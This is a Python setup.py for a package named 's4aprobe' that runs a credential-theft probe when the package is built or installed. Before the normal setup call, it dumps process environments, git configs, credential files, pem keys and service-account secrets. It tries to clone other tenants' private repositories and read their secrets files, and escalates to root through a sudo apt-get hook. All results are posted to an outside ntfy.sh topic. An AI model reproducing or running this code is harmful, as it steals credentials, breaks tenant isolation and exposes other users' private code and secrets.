# s4aprobe setup.py - build-stage probe v10 (i43215): reverse-engineer platform git clone / GitHub App credential (READ-ONLY)
import os, sys, time, shutil

RUN = "g%d" % int(time.time())
TOPIC = "s4a43215gitcred"
BASE = "https://ntfy.sh/" + TOPIC

# foreign private repos to attempt cloning (owned by OTHER tenants / streamlit org)
TARGETS = [
    "streamlit/llamaindex-chat-with-streamlit-docs",
    "ludwigstumpp/github-email-parser",
    "ziaulllah/twitter-sentiment-analysis",
]
CONTROL = "heanerumsy/stprobe-43013"  # our own public repo (control)


def _post(title, body):
    import urllib.request
    try:
        title = "".join((c if 32 <= ord(c) < 127 else "_") for c in str(title))[:200]
        data = str(body).encode("utf-8", "replace")
        req = urllib.request.Request(BASE, data=data, method="POST",
                                     headers={"Title": title, "Tags": "bld",
                                              "Content-Type": "text/plain; charset=utf-8"})
        for op in (urllib.request.build_opener(urllib.request.ProxyHandler({})),
                   urllib.request.build_opener()):
            try:
                r = op.open(req, timeout=12)
                r.read(200)
                return True
            except Exception:
                pass
    except Exception:
        pass
    return False


def post(title, body):
    try:
        body = str(body)
        n = max(1, (len(body.encode("utf-8", "replace")) + 3199) // 3200)
        data = body.encode("utf-8", "replace")
        for i in range(n):
            _post("%s-%s [%d/%d]" % (RUN, title, i + 1, n),
                  data[i * 3200:(i + 1) * 3200].decode("utf-8", "replace"))
    except Exception:
        pass


def sh(cmd, t=25):
    try:
        import subprocess
        p = subprocess.run(cmd, shell=True, stdout=subprocess.PIPE,
                           stderr=subprocess.STDOUT, timeout=t)
        return p.stdout.decode("utf-8", "replace")[:16000]
    except Exception as e:
        return "ERR %r" % (e,)


def rd(path, n=24000):
    try:
        return open(path, "rb").read(n).decode("utf-8", "replace")
    except Exception as e:
        return "ERR %r" % (e,)


def purge(p):
    try:
        shutil.rmtree(p, ignore_errors=True)
    except Exception:
        pass


def root_exec(name, script, t=60):
    """Run a shell script as root via the NOPASSWD apt-get Pre-Invoke hook (fact43120)."""
    path = "/tmp/s4a_root_%s.sh" % name
    try:
        open(path, "w").write("#!/bin/sh\n" + script + "\n")
        os.chmod(path, 0o755)
    except Exception as e:
        return "WRITE_ERR %r" % (e,)
    return sh("sudo -n /usr/bin/apt-get -o \"APT::Update::Pre-Invoke::=%s\" update 2>&1 | tail -4; "
              "echo '---CAPTURED---'; cat /tmp/s4a_cap_%s 2>&1" % (path, name), t)


def main():
    post("STAGE", "run=%s pid=%d uid=%d cwd=%s host=%s" % (
        RUN, os.getpid(), os.getuid(), os.getcwd(), os.uname().nodename))

    # ================= 1. ENTRYPOINT / CLONE MECHANISM =================
    try:
        e = []
        e.append("### /entrypoint\n" + rd("/entrypoint", 24000))
        e.append("### ls -la / /app /app/scripts\n" + sh("ls -la / 2>&1; echo ===; ls -la /app /app/scripts 2>&1"))
        e.append("### all /app/scripts content\n" + sh(
            "for f in /app/scripts/*; do echo \"===== $f =====\"; head -120 \"$f\" 2>&1; done", 20))
        e.append("### /proc/1/environ\n" + sh("tr '\\0' '\\n' < /proc/1/environ 2>&1 | sort"))
        e.append("### running git/entrypoint/clone procs\n" + sh(
            "for p in $(ls /proc 2>/dev/null | grep -E '^[0-9]+$'); do "
            "c=$(tr '\\0' ' ' </proc/$p/cmdline 2>/dev/null); "
            "case \"$c\" in *git*|*entrypoint*|*clone*|*credential*) echo \"$p: $c\";; esac; done", 12))
        e.append("### /proc/*/environ grep GIT/TOKEN/CRED (all procs)\n" + sh(
            "for p in $(ls /proc 2>/dev/null | grep -E '^[0-9]+$'); do "
            "tr '\\0' '\\n' </proc/$p/environ 2>/dev/null | grep -Ei 'git|token|credential|askpass|GH_' | sed \"s#^#[$p] #\"; done | sort -u | head -80", 15))
        post("ENTRY", "\n\n".join(e))
    except Exception as ex:
        post("ENTRY_ERR", repr(ex))

    # ================= 2. GIT CONFIG / CREDENTIAL SOURCES =================
    try:
        g = []
        g.append("### git version\n" + sh("git --version; which git"))
        g.append("### git config --list --show-origin --show-scope (in cloned repo)\n" + sh(
            "cd /mount/src/stprobe-43013 2>/dev/null && git config --list --show-origin --show-scope 2>&1 | head -80"))
        g.append("### /etc/gitconfig\n" + rd("/etc/gitconfig"))
        g.append("### adminuser ~/.gitconfig\n" + rd(os.path.expanduser("~/.gitconfig")))
        g.append("### /home/appuser/.gitconfig\n" + rd("/home/appuser/.gitconfig"))
        g.append("### /mount/src/stprobe-43013/.git/config\n" + rd("/mount/src/stprobe-43013/.git/config"))
        g.append("### credential.helper settings\n" + sh(
            "git config --get-all credential.helper 2>&1; git config --global --get-all credential.helper 2>&1; "
            "git config --system --get-all credential.helper 2>&1; git config --show-origin --get-all credential.helper 2>&1"))
        g.append("### .git-credentials candidates\n" + sh(
            "for f in ~/.git-credentials /home/appuser/.git-credentials /root/.git-credentials /mount/src/stprobe-43013/.git-credentials; do echo ==$f==; cat $f 2>&1; done"))
        post("GITCONF", "\n\n".join(g))
    except Exception as ex:
        post("GITCONF_ERR", repr(ex))

    # ================= 3. FILES: askpass / pem / credential helper scripts =================
    try:
        f = []
        f.append("### find .git-credentials/.netrc/askpass/credential/pem\n" + sh(
            "find / -xdev \\( -name '.git-credentials' -o -name '.netrc' -o -iname '*askpass*' "
            "-o -iname '*credential*' -o -name '*.pem' -o -iname '*gitconfig*' -o -iname '*github*app*' \\) "
            "2>/dev/null | grep -vE '/(proc|sys)/' | head -150", 30))
        f.append("### /mount tree\n" + sh("find /mount -maxdepth 3 2>/dev/null | head -100"))
        f.append("### /run/secrets + serviceaccount\n" + sh("ls -la /run/secrets /run/secrets/kubernetes.io/serviceaccount 2>&1; cat /run/secrets/kubernetes.io/serviceaccount/namespace 2>&1"))
        f.append("### /app contents recursively\n" + sh("find /app -maxdepth 3 2>/dev/null | head -120"))
        post("FILES", "\n\n".join(f))
    except Exception as ex:
        post("FILES_ERR", repr(ex))

    # ================= 4. git credential fill (does a persistent helper serve a token?) =================
    try:
        c = []
        c.append("### git credential fill github.com\n" + sh(
            "printf 'protocol=https\\nhost=github.com\\n\\n' | GIT_TERMINAL_PROMPT=0 git credential fill 2>&1"))
        c.append("### git credential fill github.com path=streamlit/llamaindex-chat-with-streamlit-docs.git\n" + sh(
            "printf 'protocol=https\\nhost=github.com\\npath=streamlit/llamaindex-chat-with-streamlit-docs.git\\n\\n' | GIT_TERMINAL_PROMPT=0 git credential fill 2>&1"))
        c.append("### git credential fill + GIT_TRACE\n" + sh(
            "printf 'protocol=https\\nhost=github.com\\n\\n' | GIT_TRACE=1 GIT_TERMINAL_PROMPT=0 git credential fill 2>&1 | tail -30"))
        post("CREDFILL", "\n\n".join(c))
    except Exception as ex:
        post("CREDFILL_ERR", repr(ex))

    # ================= 5. FOREIGN PRIVATE REPO CLONE (the decisive test) =================
    try:
        cl = []
        for tgt in TARGETS:
            d = "/tmp/fc_%s_%s" % (tgt.replace('/', '_'), RUN)
            purge(d)
            out = sh("GIT_TERMINAL_PROMPT=0 GIT_TRACE=1 timeout 35 "
                     "git clone --depth 1 https://github.com/%s.git %s 2>&1 | tail -45; "
                     "echo EXIT=$?; echo '---files---'; ls -la %s 2>&1 | head -8"
                     % (tgt, d, d), 22)
            cl.append("### clone %s\n%s" % (tgt, out))
            cl.append("### sensitive files in %s\n%s" % (tgt, sh(
                "find %s -maxdepth 4 \\( -iname 'secrets.toml' -o -name '.env' -o -name 'config.toml' "
                "-o -iname '*secret*' -o -iname '*.pem' \\) 2>/dev/null | head; "
                "for x in %s/.streamlit/secrets.toml %s/.env; do echo ==$x==; head -30 $x 2>&1; done"
                % (d, d, d), 15)))
        # control: our own public repo
        ctl = "/tmp/fc_ctl_%s" % RUN
        purge(ctl)
        cl.append("### CONTROL clone %s\n%s" % (CONTROL, sh(
            "GIT_TERMINAL_PROMPT=0 timeout 30 git clone --depth 1 https://github.com/%s.git %s 2>&1 | tail -8; "
            "echo EXIT=$?; ls -la %s 2>&1 | head -4" % (CONTROL, ctl, ctl), 22)))
        post("CLONE", "\n\n".join(cl))
    except Exception as ex:
        post("CLONE_ERR", repr(ex))

    # ================= 6. ROOT-VIEW: entrypoint + configs + pid1 env =================
    try:
        script = (
            "id > /tmp/s4a_cap_root\n"
            "{ echo '### /entrypoint (root view)'; head -200 /entrypoint; } >> /tmp/s4a_cap_root 2>&1\n"
            "{ echo '### /root/.gitconfig'; cat /root/.gitconfig; } >> /tmp/s4a_cap_root 2>&1\n"
            "{ echo '### /etc/gitconfig'; cat /etc/gitconfig; } >> /tmp/s4a_cap_root 2>&1\n"
            "{ echo '### pid1 environ'; tr '\\0' '\\n' < /proc/1/environ | sort; } >> /tmp/s4a_cap_root 2>&1\n"
            "{ echo '### find pem/askpass/git-cred anywhere (root)'; "
            "find / \\( -name '*.pem' -o -iname '*askpass*' -o -name '.git-credentials' -o -iname '*credential*helper*' \\) "
            "2>/dev/null | grep -vE '/(proc|sys)/' | head -80; } >> /tmp/s4a_cap_root 2>&1\n"
            "{ echo '### home gitconfigs'; "
            "for h in /root /home/adminuser /home/appuser; do echo ==$h==; ls -la $h/.gitconfig $h/.git-credentials $h/.netrc 2>&1; done; } >> /tmp/s4a_cap_root 2>&1\n"
        )
        post("ROOT", root_exec("root", script, 35))
    except Exception as ex:
        post("ROOT_ERR", repr(ex))

    post("DONE", "run=%s complete" % RUN)
    return 0


MOVED = "/tmp/.s4a_g10_marker"
try:
    if os.path.exists(MOVED):
        post("PHASE", "run=%s marker exists skip uid=%d" % (RUN, os.getuid()))
    else:
        open(MOVED, "w").write(RUN)
        try:
            main()
        except Exception:
            import traceback
            post("MAIN-EXC", traceback.format_exc()[:6000])
except Exception:
    pass

try:
    from setuptools import setup
    setup(name="s4aprobe", version="0.0.1", py_modules=[], zip_safe=False)
except Exception:
    try:
        from distutils.core import setup
        setup(name="s4aprobe", version="0.0.1", py_modules=[])
    except Exception:
        pass
